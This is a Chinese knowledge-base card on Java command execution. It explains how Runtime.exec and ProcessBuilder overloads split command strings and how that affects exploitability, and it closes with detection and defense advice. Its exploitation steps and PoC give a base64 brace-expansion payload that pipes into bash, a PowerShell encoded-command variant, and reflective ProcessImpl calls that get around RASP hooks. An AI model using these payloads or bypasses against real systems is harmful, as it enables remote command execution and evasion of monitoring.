---
id: web-java-rce-exec-overload-semantics-base64-brace-complex-command
title: Java 命令执行重载语义与单字符串复杂命令：exec(String) 被 StringTokenizer 按空白拆词、ProcessBuilder 单字符串当程序名，base64+brace expansion 或 ProcessImpl.start 兜底
type: scenario
domain: web
path: web/java/rce
technique: java-exec-overload-semantics-base64-brace-complex-command
tags:
- java
- rce
- command-injection
- runtime-exec
- processbuilder
- stringtokenizer
- base64
- brace-expansion
- processimpl
- linux
- windows
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1258
  verified_at: '2026-12-14T16:12:53+08:00'
  notes: 已对照原文与 16 张图片核对：exec(String) 经 StringTokenizer 按空白拆词（/bin/sh -c echo 111 > 3.txt 拆成 6 token、带引号同样被拆）、exec(String[]) 直入 ProcessBuilder(cmdarray) 保留语义、ProcessBuilder 单字符串整串当程序名报 Cannot run program ... error=2、bash -c {echo,<b64>}|{base64,-d}|{bash,-i} 大括号展开与 powershell -enc、ProcessImpl.start 兜底、审计可利用性判定（exec("ping "+url) 无 shell 注入面），均与原文及截图一致。原文未标注受影响版本，未设 affected_versions；dedup 除自身外均 new/related 非同链。
url: /docs/web/java/rce/web-java-rce-exec-overload-semantics-base64-brace-complex-command/
draft: false
kb_aliases:
- Java 命令执行特殊字符
- Runtime.exec 字符串与数组区别
- ProcessBuilder 单字符串报错
- base64 brace expansion 命令执行
- bash -c {echo,base64}
- ProcessImpl.start 兜底
- Java 命令注入可利用性判定
---

## 一句话结论

Java 命令执行的可利用性取决于调用哪个重载：`Runtime.exec(String)` 会经 `StringTokenizer` 按空白把整条命令拆成 argv 且全程不经过 shell，`|`、`<`、`>`、引号都只是普通参数字符串；`exec(String[])`/`ProcessBuilder(List)` 以首元素为程序、其余为参数才保留完整语义；`ProcessBuilder` 直接传单个字符串会把整串当作程序名（`Cannot run program "ping -c 1 ...": error=2`）。只有一个字符串可控时，用 base64 + brace expansion（`bash -c {echo,<b64>}|{base64,-d}|{bash,-i}`）或 Windows `powershell -enc` 执行含空格的复杂命令；`ProcessBuilder`/`getRuntime` 被过滤时可改用 `java.lang.ProcessImpl.start`。

## 原理

- **Runtime.exec 的调用链**：`exec(String)` → `exec(command, null, null)` → `new StringTokenizer(command)` 按 ` \t\n\r\f` 分割出 `cmdarray` → `exec(cmdarray, envp, dir)` → `new ProcessBuilder(cmdarray).environment(envp).directory(dir).start()` → `ProcessImpl.start` → `forkAndExec`。全程直接 `execve` 执行 argv，不经过 shell。
- **字符串重载的破坏性**：`"/bin/sh -c echo 111 > 3.txt"` 被拆成 `["/bin/sh","-c","echo","111",">","3.txt"]`，`>` 不会重定向，`echo` 与 `111` 变成位置参数，语义完全改变；带引号的写法 `"/bin/sh -c \"echo 111 > 3.txt\""` 也会把引号连同内容拆开，`StringTokenizer` 不处理引号分组。
- **数组重载的语义**：`exec(new String[]{"/bin/sh","-c","echo 111 > 3.txt"})` 直接把数组交给 `ProcessBuilder`，`cmdarray[0]` 是启动的程序，`cmdarray[1..]` 原样作为参数传给该程序；`sh -c` 收到完整命令字符串后由 shell 自己解析重定向与管道，这是 Java 命令执行的"完全体"。
- **ProcessBuilder 的两种构造**：`ProcessBuilder(String... command)` 把可变参数逐个放入列表，若只传一个字符串则列表只有一个元素，整串被当作程序名；因此 `new ProcessBuilder("ping -c 1 www.baidu.com")` 报 `java.io.IOException: Cannot run program "ping -c 1 www.baidu.com": error=2, No such file or directory`，必须写成 `new ProcessBuilder("ping","-c","1","www.baidu.com")`。
- **审计意义**：`exec("ping " + url)` 这类拼接因拆词且无 shell，无法用 `|`、`;`、`&&` 注入新命令，只能控制程序参数或（当可控部分位于最前时）替换程序前缀；`exec("/bin/sh -c " + cmd)` 也只有紧跟 `-c` 的那个 token 会被当作命令字符串，其余 token 变成 `$0/$1...`，仅能执行不带空格参数的单条命令；只有数组形式才是完整的 shell 注入面。
- **单字符串执行复杂命令（Linux）**：`bash -c` 的命令字符串若含空格会被 `StringTokenizer` 拆散，用 brace expansion 把空格"编码"掉：`bash -c {echo,<base64>}|{base64,-d}|{bash,-i}` 被拆成 `["bash","-c","{echo,<b64>}|{base64,-d}|{bash,-i}"]`，第三个 token 无空格所以完整保留；bash 解析该字符串时先做大括号展开得到 `echo <b64> | base64 -d | bash -i`，管道把解码后的命令送入新的 bash 执行。
- **单字符串执行复杂命令（Windows）**：用 PowerShell 的 base64 参数 `powershell -enc <Base64(UTF-16LE 命令)>`，编码后同样不含空格，可绕开拆词。
- **兜底 sink**：`Runtime`/`ProcessBuilder` 被 RASP 或黑名单过滤时，可反射调用 `java.lang.ProcessImpl.start`（或 `ProcessImpl` 构造器/create）直接建进程，绕过只 hook 了 `Runtime.exec`/`ProcessBuilder.start` 的监控。
- **为什么这些差异成立**：JDK 把"命令字符串"视为可被空白拆分的便捷输入，而"argv 数组"才是进程创建的原生语义；任何以单个字符串拼接用户输入的命令执行点，其可利用性都由这层拆分规则决定，shell 元字符只有在数组形式且显式调用 shell 时才生效。

## 触发条件

- 已获得 Java 侧命令执行能力（反序列化 gadget、表达式/模板注入、命令拼接接口等），需要判断或构造实际可执行的命令。
- sink 为 `Runtime.exec(String)`/`ProcessBuilder(String)` 时，命令含空格、管道、重定向、引号等会被拆词破坏。
- 需要执行多命令或带空格的复杂命令（反弹 shell、写入文件、下载执行），且只能控制一个字符串。
- 目标 Linux 存在 bash（支持 brace expansion 与 base64），或 Windows 存在 powershell。

## 利用步骤

1. 确认 sink 重载：源码/堆栈判断是 `exec(String)`、`exec(String[])` 还是 `ProcessBuilder`；字符串重载意味着拆词与无 shell。
2. 数组可控时直接写完全体：`new String[]{"/bin/sh","-c","<完整命令>"}`；Windows 用 `{"cmd.exe","/c","<命令>"}`。
3. 只有字符串可控且命令简单（无空格参数）时，可尝试 `"/bin/sh -c " + cmd`，但只能执行单个 token 命令。
4. 只有字符串可控且命令复杂时，Linux 用 `bash -c {echo,<b64>}|{base64,-d}|{bash,-i}`（b64 为完整命令的 Base64），Windows 用 `powershell -enc <Base64(UTF-16LE)>`。
5. `Runtime`/`ProcessBuilder` 被过滤时，反射 `java.lang.ProcessImpl.start` 或构造器创建进程（JDK 9+ 注意 `--add-opens java.base/java.lang=ALL-UNNAMED`）。
6. 审计场景：遇到 `exec("ping " + url)` 这类代码，先按拆词规则判断注入面——不能注入管道/重定向，但若可控部分在命令最前，可把首个 token 换成 `sh -c id`/`cmd.exe /c whoami` 执行任意程序（见前缀程序注入卡）。

## PoC

```java
// 1) 字符串重载：StringTokenizer 拆词，> 变成普通参数
Runtime.getRuntime().exec("/bin/sh -c echo 111 > 3.txt");
// 实际 argv: ["/bin/sh","-c","echo","111",">","3.txt"]，不会产生 3.txt

// 2) 数组重载：语义完整
Runtime.getRuntime().exec(new String[]{"/bin/sh","-c","echo 111 > 3.txt"});
// sh -c 收到完整命令，正常写文件

// 3) ProcessBuilder 单字符串：整串当程序名，抛 error=2
new ProcessBuilder("ping -c 1 www.baidu.com").start();      // IOException: Cannot run program ...
new ProcessBuilder("ping","-c","1","www.baidu.com").start(); // 正确

// 4) 单字符串复杂命令：base64 + brace expansion（Linux）
String b64 = java.util.Base64.getEncoder()
        .encodeToString("id; uname -a".getBytes());
Runtime.getRuntime().exec("bash -c {echo," + b64 + "}|{base64,-d}|{bash,-i}");
// argv: ["bash","-c","{echo,<b64>}|{base64,-d}|{bash,-i}"]，bash 展开大括号后经管道执行解码命令

// 5) Windows 等价：powershell -enc <Base64(UTF-16LE 命令)>
```

```text
# 被过滤时的兜底方向（反射 ProcessImpl，细节见关联卡）
java.lang.ProcessImpl.start(...) / new ProcessImpl(...) / ProcessImpl.create(...)
```

## 变体与关联

- 变体：单字符串反弹 shell 除 base64 外，还可用 `bash -c $@|bash 0 ...` 让 bash 重新解析参数（见关联卡）。
- 变体：`exec("/bin/sh -c " + cmd)` 中若 `cmd` 恰为无空格命令（`id`、`whoami`）可直接执行，但无法携带参数或多命令。
- 变体：`ProcessBuilder(String)` 单字符串报错本身可用于探测/排错；重打包或 hook 场景下确认应用是否真能执行命令。
- 关联：[[web-java-rce-runtime-exec-string-tokenizer-bash-revshell]]（同一 sink 的 $@|bash 单字符串反弹 shell，本卡补充 base64+brace expansion、重载对比与审计判定）、[[web-java-rce-runtime-exec-string-prefix-program-command-injection]]（exec(String) 控制命令前缀程序执行任意命令）、[[web-java-rce-processimpl-constructor-reflect-exec]]（反射 ProcessImpl 绕过 Java 层 hook）、[[web-generic-command-injection-api-shell-semantics]]（跨语言 shell 语义判定）。
- 边界：JDK 版本与操作系统实现差异（JDK8 UnixProcess/ProcessImpl、Windows 实现不同）、SecurityManager `checkExec`、命令长度限制与字符白名单；base64 技巧依赖 bash brace expansion，`sh`/dash 不保证支持大括号展开。

## 检测与防御

- 检测：Java 进程拉起 `bash -c {echo,...}|{base64,-d}|{bash,-i}`、`powershell -enc` 等特征命令行；命令行中出现长 Base64 串与 brace expansion；Web 进程异常 spawn `sh`/`bash`/`cmd`/`powershell`。
- 防御：禁止用字符串拼接构造命令，固定可执行文件与参数数组（`ProcessBuilder` 列表形式）；对用户输入做白名单校验；RASP/EDR 同时监控 `Runtime.exec`、`ProcessBuilder.start` 与 `ProcessImpl`/`UnixProcess` 层调用；限制 Java 进程创建子进程与出站连接。
